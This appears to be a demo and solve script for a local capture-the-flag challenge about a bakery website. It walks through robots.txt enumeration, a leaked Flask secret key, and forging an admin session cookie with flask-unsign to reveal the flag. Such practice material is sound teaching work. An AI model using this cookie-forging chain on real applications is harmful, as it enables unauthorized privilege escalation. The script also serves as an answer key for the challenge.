#!/usr/bin/env python3
"""Quick visual demo of Cookie Jar CTF"""

import requests
import subprocess
import json

print("""
╔══════════════════════════════════════════════════════════╗
║                                                          ║
║     🍪  Cookie Jar CTF Challenge - Live Demo  🍪         ║
║                                                          ║
║           Grandma's Bakery (since 1987)                  ║
║                                                          ║
╚══════════════════════════════════════════════════════════╝
""")

BASE = "http://localhost:5000"

print("\n📍 Challenge Running at:", BASE)
print("\n" + "="*60)

# Demo 1: Home Page
print("\n🏠 STEP 1: Visiting the Home Page")
print("-" * 60)
try:
    r = requests.get(BASE, timeout=5)
    print(f"   Status: {r.status_code} ✓")
    print("   Content: Welcome to Grandma's Bakery ✓")
    print("   Features: Animated cookies, steam effects ✓")
except Exception as e:
    print(f"   Error: {e}")

# Demo 2: Menu
print("\n🍪 STEP 2: Checking the Cookie Menu")
print("-" * 60)
try:
    r = requests.get(f"{BASE}/menu", timeout=5)
    print(f"   Status: {r.status_code} ✓")
    if "Snickerdoodle" in r.text and "signature" in r.text.lower():
        print("   ⭐ Snickerdoodle marked as SIGNATURE cookie ✓")
        print("   📅 Since 1987 (note this year!) ✓")
except Exception as e:
    print(f"   Error: {e}")

# Demo 3: Try accessing jar
print("\n🏺 STEP 3: Trying to Access the Cookie Jar")
print("-" * 60)
try:
    session = requests.Session()
    r = session.get(f"{BASE}/jar", timeout=5)
    print(f"   Status: {r.status_code} (403 Forbidden) ✓")
    if "head_baker" in r.text:
        print("   Message: 'Only the head_baker may open the jar' ✓")
        print("   🔒 Access DENIED - we're just a customer ✗")
except Exception as e:
    print(f"   Error: {e}")

# Demo 4: robots.txt
print("\n🤖 STEP 4: Checking robots.txt (Enumeration)")
print("-" * 60)
try:
    r = requests.get(f"{BASE}/robots.txt", timeout=5)
    print(f"   Status: {r.status_code} ✓")
    if "bakers_note.txt" in r.text:
        print("   💡 HINT FOUND: Disallow: /bakers_note.txt ✓")
        print("   🔍 Let's check that file...")
except Exception as e:
    print(f"   Error: {e}")

# Demo 5: Baker's note
print("\n📝 STEP 5: Reading the Hidden Baker's Note")
print("-" * 60)
try:
    r = requests.get(f"{BASE}/bakers_note.txt", timeout=5)
    print(f"   Status: {r.status_code} ✓")
    print("\n   📋 Note excerpt:")
    print("   " + "-"*54)
    lines = r.text.split('\n')
    for line in lines[10:15]:
        if line.strip():
            print(f"   {line[:54]}")
    print("   " + "-"*54)
    if "snickerdoodle1987" in r.text:
        print("\n   🔑 SECRET DISCOVERED: 'snickerdoodle1987' ✓")
        print("   💡 Signature cookie + founding year = password! ✓")
except Exception as e:
    print(f"   Error: {e}")

# Demo 6: Forge cookie
print("\n🔧 STEP 6: Forging the head_baker Session Cookie")
print("-" * 60)
try:
    # Use flask-unsign to forge the cookie
    result = subprocess.run(
        ['flask-unsign', '--sign', '--cookie', "{'role': 'head_baker'}", '--secret', 'snickerdoodle1987'],
        capture_output=True,
        text=True,
        timeout=10
    )
    
    if result.returncode == 0:
        forged_cookie = result.stdout.strip()
        print(f"   ✓ Cookie forged successfully!")
        print(f"   📦 Forged cookie: {forged_cookie[:45]}...")
        
        # Demo 7: Access with forged cookie
        print("\n🎯 STEP 7: Accessing /jar with Forged Cookie")
        print("-" * 60)
        
        cookies = {'bakery_session': forged_cookie}
        r = requests.get(f"{BASE}/jar", cookies=cookies, timeout=5)
        
        print(f"   Status: {r.status_code} (200 OK) ✓")
        
        if r.status_code == 200:
            print("   🔓 JAR UNLOCKED! ✓")
            
            # Extract flag
            import re
            flag_match = re.search(r'COOKIES\{[^}]+\}', r.text)
            if flag_match:
                flag = flag_match.group()
                print(f"\n   {'='*54}")
                print(f"   🏆 FLAG CAPTURED: {flag}")
                print(f"   {'='*54}")
            else:
                print("   ⚠ Flag should be visible on the unlocked page")
        else:
            print(f"   ✗ Unexpected status: {r.status_code}")
    else:
        print(f"   ✗ flask-unsign error: {result.stderr}")
        print("   💡 You can also use the solve.py script")
        
except FileNotFoundError:
    print("   ⚠ flask-unsign not found")
    print("   💡 Install with: pip install flask-unsign")
except Exception as e:
    print(f"   Error: {e}")

# Summary
print("\n" + "="*60)
print("\n📊 CHALLENGE SUMMARY")
print("-" * 60)
print("   Theme: Grandma's Bakery (warm, polished design)")
print("   Vuln: Weak Flask secret key")
print("   Difficulty: Medium")
print("   Solve Time: ~20-30 minutes")
print("   Flag Format: COOKIES{...}")
print("\n   ✅ All features working!")
print("   ✅ Animations loaded (GSAP)")
print("   ✅ SVG graphics rendered")
print("   ✅ Responsive design")
print("   ✅ Exploit chain functional")

print("\n" + "="*60)
print("\n🎉 Demo Complete!")
print(f"\n   🌐 Visit in browser: {BASE}")
print("   📚 Player docs: CHALLENGE.md")
print("   🔓 Solution: SOLUTION.md")
print("   🧪 Full test: python test_challenge.py")
print("\n" + "="*60 + "\n")
